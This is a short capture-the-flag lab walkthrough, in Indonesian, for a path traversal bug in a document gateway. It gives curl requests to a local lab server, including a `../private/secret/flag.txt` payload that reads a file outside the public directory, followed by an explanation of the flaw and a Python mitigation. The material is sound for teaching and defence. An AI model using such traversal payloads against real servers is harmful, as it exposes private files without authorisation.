# Walkthrough — Path Traversal Gateway Dokumen

1. Start lab: `BASE=http://127.0.0.1:<port>`.

2. Perilaku normal:

   ```bash
   curl -s "$BASE/api/files?name=welcome.txt"
   curl -s "$BASE/api/files?name=panduan.txt"
   ```

3. Traversal:

   ```bash
   curl -s --path-as-is "$BASE/api/files?name=../private/secret/flag.txt"
   ```

   Respons teks berisi flag `LKS{...}`.

4. Submit flag.

# Mengapa berhasil

Server melakukan `os.path.join(public_dir, name)` tanpa memastikan hasil resolve tetap berada
di bawah `public_dir`. `../` menghapus satu level direktori.

# Mitigasi

```python
from pathlib import Path
base = Path(PUBLIC).resolve()
candidate = (base / name).resolve()
if base not in candidate.parents or not candidate.is_file():
    abort(404)
```

Lebih baik lagi: gunakan peta ID → nama file yang di-allowlist.
